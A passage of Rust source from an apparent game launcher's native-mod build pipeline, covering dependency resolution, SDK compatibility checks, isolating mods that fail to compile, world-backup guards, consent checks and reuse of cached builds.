                        && !content.iter().any(|c| c.package.manifest.id == manifest.id)
                }),
        )
        .collect();
    let cross_target_key = isolate::cross_target_key(&applicable, side);
    // Installed content-only packages are checked by the game. Include them
    // in the world warning even when this build stages only native code.
    let mut all = applicable.clone();
    all.extend(
        wasm_mods
            .iter()
            .map(|m| &m.package.manifest)
            .filter(|m| m.wasm.is_none() && !applicable.iter().any(|a| a.id == m.id)),
    );
    let excluded = isolate::affected(options.skip, &all, side);
    // Disk records identify only the inputs hashed for this native build. External
    // Wasm packages are selected again by the game when it loads the instance.
    let requested_only = |excluded: &[LeftOut]| {
        excluded
            .iter()
            .filter(|m| requested_ids.contains(m.id.as_str()))
            .cloned()
            .collect::<Vec<_>>()
    };
    let left_out = requested_only(&excluded);
    all.retain(|m| !excluded.iter().any(|l| l.id == m.id));
    let applicable = applicable
        .into_iter()
        .filter(|m| !excluded.iter().any(|l| l.id == m.id))
        .collect::<Vec<_>>();
    let (mods, declared): (Vec<Bundle>, Vec<Vec<dependencies::Dependency>>) = mods
        .into_iter()
        .zip(declared)
        .filter(|(b, _)| !left_out.iter().any(|l| l.id == b.manifest.id))
        .unzip();
    // A retry that left every native mod out (the player chose to build
    // without what doesn't fit) still builds the stock game, recording
    // them as left out; only a build that never had native mods to begin
    // with has nothing to do (#24310).
    if mods.is_empty()
        && options.skip.is_empty()
        && requested.iter().all(|b| b.manifest.wasm.is_none())
    {
        return Err(Failed::Nothing);
    }
    let inputs: Vec<_> = mods
        .iter()
        .zip(&declared)
        .map(|(bundle, deps)| dependencies::Mod {
            id: &bundle.manifest.id,
            version: &bundle.manifest.version,
            has_api: true,
            code: true,
            dependencies: deps,
        })
        .collect();
    // Native sources live beside the instance's horizon-mods directory. Read
    // its policy before compiling, but never use dispatch overrides to stage
    // an incomplete or reversed Cargo library graph.
    let overrides = dependencies::Overrides::read(
        &instance.join(horizon_platform::mod_package::mod_list::DIR),
    )?;
    dependencies::resolve_manifests(&applicable, side, &overrides)
        .map_err(|error| error.to_string())?;
    let resolution = dependencies::resolve_links(&inputs)
        .map_err(|error| format!("code link requirements refused: {error}"))?;
    // The build goes on without the mods `left`, which stopped it with `error`: nothing after this
    // says so.
    let leave_out = |left: Vec<LeftOut>, error: &str, compiling, build: &str| -> Failed {
        let ids: Vec<&str> = left.iter().map(|l| l.id.as_str()).collect();
        let _ = append_log(&format!("[{}] stopped the build: {error}", ids.join(", ")));
        if let Some(home) = options.worlds {
            let going = isolate::affected(&left, &all, side);
            let guarded = guard_worlds(home, &going, &[], build, &options.back_up, progress);
            if let Err(stop) = guarded {
                return stop;
            }
        }
        let labels: Vec<String> = left.iter().map(LeftOut::label).collect();
        Failed::Mods {
            error: format!("{}\n\n{error}", labels.join("\n")),
            compiling,
            left,
            grouped: false,
        }
    };
    if let Some(retry) = options.back_up.recovery() {
        let left = retry.exclusions(origin, &digests)?;
        if options.skip.is_empty() && !left.is_empty() {
            let mut stop = leave_out(left, tr("The game failed to start."), false, origin);
            if let (Failed::Worlds(stake), Some(home)) = (&mut stop, options.worlds) {
                let worlds = crate::worlds::list(home);
                let saved = crate::worlds::saved_with(&worlds, &stake.mods);
                // Only for exactly what the player agrees to: a world can change in between.
                if options.back_up.and(BackUp::shown(&saved)) == stake.agreed {
                    stake.text = fit::worlds_after_failed_start(&saved);
                }
            }
            return Err(stop);
        }
    }
    let mut projects = Vec::with_capacity(mods.len());
    for bundle in &mods {
        match api::Project::read(bundle) {
            Ok(project) => projects.push(project),
            Err(error) if target == Target::Server => return Err(error.to_string().into()),
            Err(error) => {
                let error = error.to_string();
                let build = sdk_cache::shown(&build_revision(base, built_on.as_ref())?, None);
                let why = isolate::Why::DidNotBuild(Some(error.clone()));
                let left = vec![LeftOut::new(bundle, why)];
                return Err(leave_out(left, &error, false, &build));
            }
        }
    }
    for &index in &resolution.order {
        let bundle = &mods[index];
        if !bundle.manifest.internals.is_empty() {
            let paths = bundle
                .manifest
                .internals
                .iter()
                .map(|internal| internal.path.as_str())
                .collect::<Vec<_>>()
                .join(", ");
            append_log(&trf(
                "{mod} uses {count} game internals: {paths}",
                &[
                    ("mod", &bundle.manifest.id),
                    ("count", &bundle.manifest.internals.len().to_string()),
                    ("paths", &paths),
                ],
            ))?;
        }
    }
    timed("native.dependencies", resolving)?;
    let checking = std::time::Instant::now();
    let revision = build_revision(base, built_on.as_ref())?;
    let developer = crate::developer_install::is_developer(origin);
    let sdk_base = sdk_cache::reader();
    // A developer install's checkout has no published surface to test against: its mods are
    // made for it exactly. Any other build tests each mod made for another build (SDK design §10).
    // Android's app has a kit of its own instead of a published SDK (horizon-android-launcher's
    // kit.rs): there the compile is the only test, and a mod that fails it is left out.
    let compile_tells = cfg!(target_os = "android") && developer;
    let sdk = if developer {
        if let Some(list) = mismatch(&mods, &revision).filter(|_| !compile_tells) {
            return Err(Failed::Mismatch(list));
        }
        None
    } else {
        check_cancelled()?;
        Some(sdk_cache::index(&sdk_base, &revision).map_err(refused_unless_stopped)?)
    };
    timed("native.sdk", checking)?;
    let judging = std::time::Instant::now();
    let mut fitted: Vec<String> = Vec::new();
    let mut untested: Vec<String> = mods
        .iter()
        .filter(|bundle| compile_tells && bundle.native().horizon != revision)
        .map(|bundle| bundle.manifest.id.clone())
        .collect();
    // Only the window can offer recovery after startup fails.
    let can_recover = target == Target::Client && options.interactive && !options.external_source;
    if let Some(sdk) = &sdk {
        progress(Step::Checking(projects.len()));
        let verdicts = judge_all(&projects, sdk, &sdk_base, can_recover, &check_cancelled)
            .map_err(refused_unless_stopped)?;
        let mut unusable = Vec::new();
        for (id, verdict) in verdicts {
            match verdict {
                fit::Verdict::MadeFor => {}
                fit::Verdict::Fits { .. } => fitted.push(id),
                fit::Verdict::Untested { ref misfits, .. } => {
                    append_log(&format!("{id}: {}", fit::line(&id, &verdict, &sdk.shown())))?;
                    for misfit in misfits {
                        append_log(&format!("{id}: {}", fit::change(misfit)))?;
                    }
                    untested.push(id);
                }
                unfit => unusable.push((id, unfit)),
            }
        }
        if !unusable.is_empty() {
            let shown = sdk.shown();
            let texts: Vec<String> = unusable
                .iter()
                .map(|(id, verdict)| fit::refusal(id, verdict, &shown))
                .collect();
            for (id, verdict) in &unusable {
                // The log has every changed item; messages name at most a few.
                if let fit::Verdict::DoesNotFit { misfits, .. } = verdict {
                    for misfit in misfits {
                        append_log(&format!("{id}: {}", fit::change(misfit)))?;
                    }
                }
            }
            for text in &texts {
                append_log(text)?;
            }
            // A server has no Mods page: the refusal and what to do are printed, and nothing is
            // switched off for it.
            if target == Target::Server {
                return Err(texts.join("\n\n").into());
            }
            let unfit: Vec<LeftOut> = unusable
                .iter()
                .filter_map(|(id, verdict)| {
                    let bundle = mods.iter().find(|b| &b.manifest.id == id)?;
                    let line = fit::line(id, verdict, &shown);
                    let why = if verdict.newer_build().is_some() {
                        isolate::Why::Newer(line)
                    } else {
                        isolate::Why::Unfit(line)
                    };
                    Some(LeftOut::new(bundle, why))
                })
                .collect();
            let left = isolate::affected(&unfit, &all, side);
            if let Some(home) = options.worlds {
                guard_worlds(home, &left, &unusable, &shown, &options.back_up, progress)?;
            }
            // Several mods that don't fit read as one refusal, not one
            // paragraph per mod (#24312); mixed verdicts keep theirs.
            let (error, grouped) = if unusable.len() > 1
                && unusable
                    .iter()
                    .all(|(_, verdict)| matches!(verdict, fit::Verdict::DoesNotFit { .. }))
            {
                (fit::refusal_grouped(&unusable, &shown), true)
            } else {
                (texts.join("\n\n"), false)
            };
            return Err(Failed::Mods {
                left: requested_only(&left),
                error,
                compiling: false,
                grouped,
            });
        }
    }
    timed("native.fit", judging)?;
    if target == Target::Server {
        let preparing = std::time::Instant::now();
        // The server export never carries a jar that takes no `data/`: no server opens it.
        let jars = horizon_platform::mod_package::manifest::jar_requirements_for(
            horizon_platform::mod_package::manifest::Side::Server,
            mods.iter()
                .map(|bundle| (bundle.manifest.id.as_str(), bundle.manifest.jar.as_slice())),
        )
        .map_err(|error| crate::jars::LaunchError::Conflict(error).to_string())?;
        crate::jars::prepare(
            &backend::game_home(),
            &jars,
            crate::jars::Permission::headless(options.allow_jar_downloads),
        )
        .map_err(|error| error.to_string())?;
        timed("native.jars", preparing)?;
    }
    let pinning = std::time::Instant::now();
    // A mod made for another build that doesn't compile on this one is switched off here, and the
    // others build: the compile is the final check.
    // Switching it off follows the world rules like any other switch-off: when worlds were saved
    // with it (or with a mod that needs it), the build stops unless the player chose to back
    // them up.
    let (worlds, back_up) = (options.worlds, &options.back_up);
    let shown = sdk
        .as_ref()
        .map_or_else(|| sdk_cache::shown(&revision, None), |sdk| sdk.shown());
    let blame_on = |e: Stopped, found: culprit::Found| -> Failed {
        let failed = found.mods;
        let left: Vec<LeftOut> = mods
            .iter()
            .filter(|b| failed.contains(&b.manifest.id))
            .map(|b| {
                let own = found.error.as_ref().unwrap_or(&e);
                let why = culprit::reason(own, &b.manifest.id);
                // A successful retry still needs the compiler error for the
                // Nightly comparison. Attribute it only to a single culprit.
                let id = &b.manifest.id;
                let can_record = failed.len() == 1
                    && (1..=64).contains(&id.len())
                    && id
                        .bytes()
                        .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == b'_');
                if let Some(diagnostic) =
                    can_record.then(|| culprit::compile_excerpt(own)).flatten()
                {
                    // A successful retry can add arbitrarily much output to build.log.
                    let dir = root().join("compile-diagnostics");
                    if let Err(error) = fs::create_dir_all(&dir)
                        .and_then(|()| fs::write(dir.join(format!("mod-{id}")), diagnostic))
                    {
                        log_warning(&error.to_string());
                    }
                }
                LeftOut::new(b, isolate::Why::DidNotBuild(Some(why)))
            })
            .collect();
        if left.is_empty() {
            return e.into();
        }
        // Every mod that is only tried may fail; one that fits failing is the exception,
        // unless the launcher itself refused it or gave it other versions of its crates.
        let compiling = !e.is_refusal()
            && left
                .iter()
                .any(|l| fitted.contains(&l.id) && !e.moved.contains(&l.id));
        leave_out(left, &e, compiling, &shown)
    };
    // Mods in the order they compile, for telling which one stopped it.
    let suspects: Vec<culprit::Mod<'_>> = resolution
        .order
        .iter()
        .map(|&index| {
            let id = mods[index].manifest.id.as_str();
            let place = |id: &str| {
                let mut order = resolution.order.iter();
                order.position(|&other| mods[other].manifest.id == id)
            };
            let untested = untested.iter().any(|m| m == id);
            culprit::Mod {
                id,
                package: &projects[index].package,
                blameable: untested || fitted.iter().any(|m| m == id),
                untested,
                needs: declared[index]
                    .iter()
                    .filter(|dependency| !dependency.optional)
                    .filter_map(|dependency| place(&dependency.id))
                    .collect(),
            }
        })
        .collect();
    // A server export leaves nothing out.
    if target == Target::Client {
        // Without the list nothing is known about a revision, and the build says so below.
        let known = |revision: &str| {
            let key = format!("horizon-mixins@{revision}");
            let has = listed(|lists| Ok(lists.releases()?.objects.contains_key(&key)));
            revision == MIXINS_REV || has.unwrap_or(true)
        };
        if let Some(bundle) = unlisted_mixins(&mods, known) {
            let id = &bundle.manifest.id;
            let why = trf(
                "{mod} is switched off here: it was made with mod tools that Horizon doesn't know, so it can't be built together with your other mods. Its author has to build it again with the current ones.",
                &[("mod", id)],
            );
            let found = culprit::Found {
                mods: vec![id.clone()],
                error: None,
            };
            return Err(blame_on(Stopped::because(id, why), found));
        }
    }
    let mixins = newest(
        &mods,
        "horizon-mixins",
        |b| Some(&b.native().mixins),
        || Ok(MIXINS_REV.into()),
        Some(MIXINS_REV),
        |r| committed(&format!("horizon-mixins@{r}")),
    )?;
    timed("native.pins", pinning)?;
    let lookup = std::time::Instant::now();
    // Keep developer provenance distinct from a signed base at the same source commit.
    let developer_key = crate::developer_install::is_developer(origin)
        .then(|| format!("{}:{origin}", platform.cache_key().unwrap_or_default()));
    let sdk_key = sdk.as_ref().map(|sdk| sdk.sha256());
    let recovery_key = options
        .back_up
        .recovery()
        .map(|retry| retry.cache_key(sdk_key.unwrap_or_default()));
    let platform_key = developer_key.as_deref().or(platform.cache_key());
    let linked =
        cross_target_key.map(|edges| format!("{}:wasm:{edges}", platform_key.unwrap_or_default()));
    // A window trial and a strict command-line build can compile different
    // executables from the same requested files, even after an isolation retry.
    let trial_build = can_recover
        && requested.iter().any(|m| {
            m.manifest.native.as_ref().is_some_and(|n| {
                n.horizon != revision
                    && (!n.mixin.is_empty() || !n.module.is_empty() || !n.bridge.is_empty())
            })
        });
    let key = linked.as_deref().or(platform_key);
    let trial_key = trial_build.then(|| trial_key(key.unwrap_or_default(), &left_out));
    let version = version_by(
        RULES,
        &revision,
        &mixins,
        profile,
        target,
        trial_key.as_deref().or(key),
        recovery_key.as_deref().or(sdk_key),
        options.external_source,
        &requested,
    )?;
    if let Some(reason) = prebuilt::refusal(&projects, &declared) {
        let refused = suspects
            .iter()
            .filter(|m| m.blameable && Some(m.id) == reason.mod_id())
            .map(|m| m.id.to_owned())
            .collect();
        let found = culprit::Found {
            mods: refused,
            error: None,
        };
        return Err(blame_on(reason.to_string().into(), found));
    }
    // Reuse only after the current policy, fit and consent checks. The version covers every
    // requested mod, but isolation can change which of them the executable actually contains.
    let directory = target.directory(&version);
    let marker = directory.join(".installed");
    let kept = (marker.is_file() && directory.join(target.binary()).is_file())
        .then(|| about_in(&directory))
        .flatten()
        .filter(|record| {
            record.target == target
                && record.horizon == revision
                && left_out
                    .iter()
                    .all(|left| record.left_out.iter().any(|old| old.id == left.id))
                // A failed compile is remembered until the inputs change. Fit exclusions,
                // on the other hand, must still be warranted by today's SDK check.
                && record.left_out.iter().all(|old| {
                    // One without its reason is from a launcher that refused more mods.
                    !matches!(old.why, Why::Unfit(_) | Why::Newer(_) | Why::DidNotBuild(None))
                        || left_out.iter().any(|left| left.id == old.id)
                })
        });
    timed("native.lookup", lookup)?;
    check_cancelled()?;
    if !approval::granted(&backend::Settings::load(), &authorization.grant) {
        return Err(Failed::NoConsent);
    }
    if let Some(record) = kept {
        if let Some(home) = worlds {
            let going = isolate::affected(&record.left_out, &all, side);
            guard_reused(home, &going, &excluded, &shown, back_up, progress)?;
        }
        timed("native.reuse", started)?;
        progress(Step::Plan(Plan::UpToDate, profile));
        // Used again: it counts as the newest of the builds kept (`prune`).
        let _ = fs::write(marker, "");
        if options.diagnostics.timings {
            let step = Step::Timings(None);
            let _ = append_log(&step.label());
            progress(step);
        }
        let _ = fs::remove_dir_all(&incoming);
        return Ok(Built {
            version,
            plan: Plan::UpToDate,
            profile,
            secs: started.elapsed().as_secs(),
            left_out: record.left_out,
        });
    }
    timed("Planning the build", started)?;
    let fetching = std::time::Instant::now();
    let (game, sdk_index_sha256) = {
        #[cfg(target_os = "android")]
        let local = Some(crate::android::kit()?.join("sdk"));
        #[cfg(not(target_os = "android"))]
        let local = developer_key
            .is_some()
            .then(|| std::env::var_os(prebuilt::DEVELOPER_SDK))
            .flatten()
            .map(PathBuf::from);
        match (local, &sdk) {
            (Some(local), _) => (prebuilt::developer(&revision, target, &local)?, None),
            (None, sdk) => {
                // A developer install without its own prebuilt game uses its commit's SDK
                // release, when one is published.
                let fetched;
                let sdk = match sdk {
                    Some(sdk) => sdk,
                    None => {
                        check_cancelled()?;
                        fetched = sdk_cache::index(&sdk_base, &revision)
                            .map_err(refused_unless_stopped)?;
                        &fetched
                    }
                };
                let shown = sdk.shown();
                let package = sdk_cache::slices(
                    lease,
                    sdk,
                    &sdk_base,
                    prebuilt::Route::of(&projects),
                    target,
                    // Nothing to fetch (every slice kept from an earlier build) is said as such,
                    // never as a download of nothing.
                    &|got: sdk_cache::Fetched| {
                        progress(match got.total {
                            0 => Step::ToolsKept {
                                build: shown.clone(),
                            },
                            total => Step::Tools {
                                build: shown.clone(),
                                done: got.done,
                                total,
                            },
                        })
                    },
                    &check_cancelled,
                )
                .map_err(refused)?;
                // Include the index actually used for these slices, even when
                // a developer checkout fell back to the published SDK.
                (package, Some(sdk.sha256().to_owned()))
            }
        }
    };
    timed("Checking the prebuilt game", fetching)?;
    check_cancelled()?;
    progress(Step::Plan(Plan::Prebuilt, profile));
    // The record carries each declaration's hash as the build checked it: an absent one from
    // the pinned catalog (`internals::Catalog::pinned`).
    let about = |route: &str, catalog: &internals::Catalog, renamed: &[String]| {
        serde_json::json!({
            "base": origin,
            "horizon": revision,
            "horizon_mixins": mixins,
            "rust": rust_toolchain::VERSION,
            "profile": profile.name(),
            "route": route,
            "external_source": options.external_source,
            "rules": RULES,
            "trial_build": trial_build,
            "startup_retry": options.back_up.recovery().is_some(),
            "left_out": left_out.iter().map(|left| {
                let mut json = left.to_json();
                json["sha256"] = serde_json::json!(digests.get(&left.id));
                json
            }).collect::<Vec<_>>(),
            "target": target.name(),
            "rust_target": platform.target,
            "secs": started.elapsed().as_secs(),
            "mods": requested.iter().filter(|m| !left_out.iter().any(|l| l.id == m.manifest.id)).map(|m| {
                let pinned = catalog.pinned(&m.manifest);
                serde_json::json!({
                    "id": m.manifest.id,
                    "version": m.manifest.version,
                    "sha256": digests.get(&m.manifest.id),
                    "internals": pinned.internals,
                    "renamed": renamed.contains(&m.manifest.id),
                    "trial": trial_build && untested.contains(&m.manifest.id) && m.manifest.native.as_ref().is_some_and(|n| !n.mixin.is_empty() || !n.module.is_empty() || !n.bridge.is_empty()),
                })
            }).collect::<Vec<_>>(),
        })
    };
    let linker = || match target {
        // The headless build links none of the sound or controller libraries: it needs
        // only a C compiler and the C library's headers ([`rust_toolchain::linker_server`]).
        Target::Client => rust_toolchain::linker(),
        Target::Server => rust_toolchain::linker_server(),
    };
    {
        let game = &game;
        let checking = std::time::Instant::now();
        linker()?;
        let rust = rust_toolchain::install_until(|f| progress(Step::Rust(f)), &check_cancelled)?;
        timed("Checking the Rust toolchain", checking)?;
        progress(Step::PrebuiltMods(None));
        let compiling = std::time::Instant::now();
        let route = prebuilt::Route::of(&projects);
        append_log(&trf(
            "Native mods route: {route}.",
            &[("route", route.name())],
        ))?;
        // What compiles: the mods, those with new names in this SDK as the renamed copies.
        let renames::Sources {
            bundles: mods,
            renamed,
            as_written,
            held,
        } = renames::sources(&projects, &game.api, &root().join("renamed-mods"))?;
        for (id, name, called) in &held {
            append_log(&format!(
                "{id}: {}",
                trf(
                    "The name {name} inside the macro {macro} stays as written.",
                    &[("name", name), ("macro", called)]
                )
            ))?;
        }
        for (id, name) in &as_written {
            append_log(&format!(
                "{id}: {}",
                trf(
                    "Not adjusted to this Nightly: it uses the name {name} for something of its own.",
                    &[("name", name)]
                )
            ))?;
        }
        for id in &renamed {
            append_log(&format!(
                "{id}: {}",
                tr("Made for an earlier Nightly, adjusted to this one.")
            ))?;
        }
        let projects = mods
            .iter()
            .map(api::Project::read)
            .collect::<Result<Vec<_>, _>>()
            .map_err(|error| error.to_string())?;
        let compile = |purpose: approval::Compilation,
                       projects: &[api::Project<'_>],
                       declared: &[Vec<dependencies::Dependency>],
                       resolution: &dependencies::Resolution,
                       progress: &dyn Fn(Step)| {
            check_cancelled()?;
            if !approval::granted(&backend::Settings::load(), &authorization.grant) {
                return Err(Failed::NoConsent.to_string().into());
            }
            prebuilt::compile(
                &rust,
                game,
                &root().join("prebuilt-build"),
                folder,
                route,
                projects,
                declared,
                resolution,
                &|inventory, lock, commit| {
                    authorization.registry(
                        inventory,
                        lock,
                        (commit, sdk_index_sha256.as_deref()),
                        purpose,
                        options.interactive,
                        options.registry_consent,
                    )
                },
                options.diagnostics,
                &|report| {
                    let step = Step::Timings(report);
                    let _ = append_log(&step.label());
                    progress(step);
                },
                &|id, done, total| {
                    progress(Step::Mod {
                        id: id.to_owned(),
                        done,
                        total,
                    })
                },
                &|done, total| progress(Step::PrebuiltMods(Some((done, total)))),
                progress,
            )
        };
        // Some of the mods, given as places in `resolution.order`, on the same route and into
        // the same folders, so that only what changed compiles again.
        let compile_some = |places: &[usize]| -> Result<(), Stopped> {
            check_cancelled()?;
            let chosen: Vec<usize> = places.iter().map(|&at| resolution.order[at]).collect();
            let names: Vec<&str> = chosen
                .iter()
                .map(|&index| mods[index].manifest.id.as_str())
                .collect();
            append_log(&format!(
                "Finding the mod that stops the build: trying [{}]",
                names.join(", ")
            ))?;
            // One step for all the tries: each one's own would fill the bar again.
            progress(Step::Finding);
            let projects = chosen
                .iter()
                .map(|&index| api::Project::read(&mods[index]))
                .collect::<Result<Vec<_>, _>>()
                .map_err(|error| error.to_string())?;
            let declared: Vec<_> = chosen.iter().map(|&i| declared[i].clone()).collect();
            let resolution = dependencies::Resolution {
                order: (0..chosen.len()).collect(),
                warnings: Vec::new(),
            };
            // The timing report is this try's now: it took the place of the last one.
            let timings = |step: Step| {
                if matches!(step, Step::Timings(_)) {
                    progress(step);
                }
            };
            let built = compile(
                approval::Compilation::Diagnostic,
                &projects,
                &declared,
                &resolution,
                &timings,
            )
            .map(drop);
            if let Err(error) = &built {
                append_log(&format!("That build failed too: {error}"))?;
            }
            built
        };
        let (binary, libraries) = match compile(
            approval::Compilation::Build,
            &projects,
            &declared,
            &resolution,
            progress,
        ) {
            Ok(built) => built,
            // A server export leaves nothing out.
            Err(error) if target == Target::Server => return Err(error.into()),
            Err(error) => {
                let found = culprit::find(&error, &suspects, compile_some);
                check_cancelled()?;
                return Err(blame_on(error, found));
            }
        };
        // The whole step; the tool's own build and the function replacement have their lines.
        append_log(&trf(
            "Mods compiled against the prebuilt game in {seconds} s",
            &[(
                "seconds",
                &format!("{:.1}", compiling.elapsed().as_secs_f64()),
            )],
        ))?;
        check_cancelled()?;
        progress(Step::Install);
        let installing = std::time::Instant::now();
        let ordered: Vec<_> = resolution.order.iter().map(|&i| mods[i].clone()).collect();
        install(
            base,
            &version,
            target,
            &binary,
            &libraries,
            &about(
                route.name(),
                &internals::Catalog::read(&game.api)?,
                &renamed,
            ),
            &ordered,
            progress,
        )?;
        timed("Installing the build", installing)?;
    }
    let _ = fs::remove_dir_all(&incoming);
    Ok(Built {
        version,
        plan: Plan::Prebuilt,
        profile,
        secs: started.elapsed().as_secs(),
        left_out,
    })
}

/// How many times a build compiles again without the mods the compiler's errors were traced to:
/// each costs a compile, where a mod that doesn't apply costs only horizon-mixins' run.
const COMPILE_RETRIES: usize = 3;

/// Runs `pipeline` until it builds, each time without the mods that stopped it before (they
/// are said with `progress` as they are left out, and those needing them once it built). The
/// error, when it can't, starts with the mods already left out.
fn isolated(
    mut pipeline: impl FnMut(&[LeftOut]) -> Result<Built, Failed>,
    progress: &impl Fn(Step),
) -> Result<Built, Failed> {
    let mut skip: Vec<LeftOut> = Vec::new();
    let mut compiles = 0;
    let mut last = String::new();
    let mut last_grouped = false;
    let said = |skip: &[LeftOut], error: String| {
        let labels: Vec<String> = skip.iter().map(LeftOut::label).collect();
        Failed::Other(match labels.is_empty() {
            true => error,
            false => format!("{}\n\n{error}", labels.join("\n")),
        })
    };
    loop {
        match pipeline(&skip) {
            Ok(built) => {
                for left in built.left_out.iter().filter(|l| !skip.contains(l)) {
                    log_warning(&left.label());
                    progress(Step::LeftOut(left.clone()));
                }
                return Ok(built);
            }
            Err(Failed::Mods {
                left,
                error,
                compiling,
                grouped,
            }) => {
                compiles += usize::from(compiling);
                let new: Vec<LeftOut> = left
                    .into_iter()
                    .filter(|l| !skip.iter().any(|s| s.id == l.id))
                    .collect();
                if new.is_empty() || compiles > COMPILE_RETRIES {
                    // A grouped refusal already names every mod left out;
                    // labels above it would say the same thing twice.
                    return Err(if grouped {
                        Failed::Other(error)
                    } else {
                        said(&skip, error)
                    });
                }
                for left in new {
                    log_warning(&left.label());
                    progress(Step::LeftOut(left.clone()));
                    skip.push(left);
                }
                last_grouped = grouped;
                last = error;
            }
            // Nothing was left out yet: there is no earlier diagnostic to repeat.
            Err(Failed::Nothing) if skip.is_empty() => return Err(Failed::Nothing),
            Err(Failed::Nothing) if last_grouped => return Err(Failed::Other(last)),
            Err(Failed::Nothing) => return Err(said(&skip, last)),
            Err(failure @ Failed::Mismatch(_)) if !skip.is_empty() => {
                return Err(said(&skip, failure.to_string()))
            }
            Err(Failed::Other(error)) if error != CANCELLED => return Err(said(&skip, error)),
            Err(other) => return Err(other),
        }
    }
}

/// Builds `folder`'s mods on the Horizon revision they pin (else `base`'s, the installed version
/// whose game files the build reuses: a native build's own revision when it is one, [`base_for`])
/// and points `instance` at the build, the default one included. Returns the build's version; a
/// build already made is used again. Mods pinning different revisions cannot build together:
/// [`Failed::Mismatch`] names them; `cargo horizon-mod update --horizon
/// <commit>` in each mod's folder pins it to the installed game, then build again.
/// `profile` is an explicit override; None applies the instance's choice only when needed.
pub fn build(
    base: &str,
    folder: &Path,
    instance: &Instance,
    profile: Option<Profile>,
    asked: Asked,
    progress: impl Fn(Step),
    registry_consent: impl Fn(&RegistryInventory) -> bool,
) -> Result<String, Failed> {
    arm_cancel();
    build_then(
        base,
        || Ok(folder.to_owned()),
        folder == installed_incoming(),
        instance,
        profile,
        asked,
        progress,
        registry_consent,
        None,
        |result| result,
    )
}

/// [`build`] of the native mods turned on in `instance`, staged once the build has its turn and
/// lease ([`build_then`]): a build queued behind another never replaces the shared staging folder
/// that one builds from (#19294).
pub fn build_installed(
    base: &str,
    instance: &Instance,
    profile: Option<Profile>,
    asked: Asked,
    progress: impl Fn(Step),
    registry_consent: impl Fn(&RegistryInventory) -> bool,
) -> Result<String, Failed> {
    arm_cancel();
    build_then(
        base,
        || stage_for_build(&instance.home),
        true,
        instance,
        profile,
        asked,
        progress,
        registry_consent,
        None,
        |result| result,
    )
}

/// Held by a build from start to the end of its cleanup, within this launcher (#18669).
static BUILD_TURN: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// What [`build_turn`] hands a build: its turn in this launcher, and the build lease (or why
/// there is none).
type Turn = (
    std::sync::MutexGuard<'static, ()>,
    Result<crate::native_cache::Cache, String>,
);

/// Waits for this launcher's last build to end its cleanup: it hands its result on before the
/// cleanup ends, so a build started meanwhile (Try again, or backing up worlds) waits instead
/// of being refused as busy. Then waits for the build lease ([`lease`]) another launcher's
/// build, a cache cleanup or Settings → Storage may hold (#19294). Stop ends either wait.
/// Native mods turned off meanwhile are checked again once both are taken, before any build
/// step. Every wait a window build needs before it starts belongs here.
fn build_turn(progress: &impl Fn(Step)) -> Result<Turn, Failed> {
    let mut waiting = false;
    let turn = loop {
        match BUILD_TURN.try_lock() {
            Ok(turn) => break turn,
            Err(std::sync::TryLockError::Poisoned(poisoned)) => break poisoned.into_inner(),
            Err(std::sync::TryLockError::WouldBlock) => {}
        }
        if !waiting {
            waiting = true;
            progress(Step::Waiting);
        }
        check_cancelled()?;
        std::thread::sleep(std::time::Duration::from_millis(100));
    };
    // A Stop pressed before this build's worker ran ends it here, not at its first command.
    check_cancelled()?;
    let cache = lease(progress)?;
    require_consent()?;
    Ok((turn, cache))
}

/// Moves an instance to the build of the version it is given.
pub type Switch<'a> = dyn Fn(&str) -> Result<(), String> + 'a;

/// [`build`], handing its result to `deliver` before the old-build cleanup runs (under the same
/// build lease), so the window need not wait for the cleanup. Returns what `deliver` returned,
/// once the cleanup has ended. `stage` gives the folder of mods to build; it runs once this build
/// has its turn and its lease, so what it writes (the shared [`stage_for_build`] folder) is not
/// replaced by a build it waited for. `installed` says whether those are the instance's
/// installed mods ([`stage_for_build`]), whose old-format files the log warns of.
/// With `switch` it ends with that instead of only pointing the instance at the build: an update
/// whose mods change with it. The backups the player agreed to are then `switch`'s to make, once the
/// build is there.
#[allow(clippy::too_many_arguments)]
pub fn build_then<R>(
    base: &str,
    stage: impl FnOnce() -> Result<PathBuf, String>,
    installed: bool,
    instance: &Instance,
    profile: Option<Profile>,
    asked: Asked,
    progress: impl Fn(Step),
    registry_consent: impl Fn(&RegistryInventory) -> bool,
    switch: Option<(&Path, &Switch<'_>)>,
    deliver: impl FnOnce(Result<String, Failed>) -> R,
) -> R {
    let Asked {
        caller,
        mut back_up,
        diagnostics,
    } = asked;
    if let Some(retry) = back_up.recovery() {
        if switch.is_some()
            || !installed
            || !retry.applies(instance)
            || crate::held_update::unchanged(instance).is_err()
        {
            return deliver(Err(Failed::Other(crate::held_update::changed().into())));
        }
    }
    if switch.is_some() {
        back_up = BackUp::Later(Box::new(back_up));
    }
    if let Err(error) = require_consent() {
        return deliver(Err(error));
    }
    // Refreshed before the turn and lease are taken: nothing waits behind its fetch.
    let _lists = Operation::start();
    let (_turn, cache) = match build_turn(&progress) {
        Ok(turn) => turn,
        Err(error) => return deliver(Err(error)),
    };
    if let Some(error) = backend::native_mod_architecture_error() {
        return deliver(Err(Failed::Other(error)));
    }
    let said = |error: &Failed| error.said(caller);
    let attempt = |cache: Result<&crate::native_cache::Cache, &str>| {
        // After `logged` empties the log: the player reads it to learn why a mod is missing.
        if installed {
            warn_legacy(&instance.home)?;
        }
        let lease = cache.map_err(|error| Failed::Other(error.into()))?;
        let staging = std::time::Instant::now();
        let folder = stage()?;
        timed("native.stage", staging)?;
        let folder = folder.as_path();
        // The only automatic profile is Optimized. Let the pipeline check the copied mods
        // once, rather than first judging the unprotected source folder for a route preview.
        check_cancelled()?;
        let profile = profile.unwrap_or_default();
        let mut first_attempt = None;
        let requirements = isolate::Requirements::default();
        let built = isolated(
            |skip| {
                pipeline(
                    lease,
                    base,
                    folder,
                    profile,
                    Target::Client,
                    BuildOptions {
                        external_source: !installed,
                        interactive: caller == Caller::Window,
                        replacements: switch.map(|(folder, _)| folder),
                        first_attempt: Some(&mut first_attempt),
                        requirements: Some(&requirements),
                        skip,
                        registry_consent: Some(&registry_consent),
                        worlds: Some(&instance.home),
                        back_up: back_up.clone(),
                        diagnostics,
                        ..BuildOptions::default()
                    },
                    &progress,
                )
            },
            &progress,
        )
        .map_err(|failed| match failed {
            // "Stay" keeps the build the instance plays now.
            Failed::Worlds(stake) => Failed::Worlds(Box::new(AtStake {
                stay: playing(instance),
                base: base.to_owned(),
                ..*stake
            })),
            other => other,
        })?;
        check_cancelled()?;
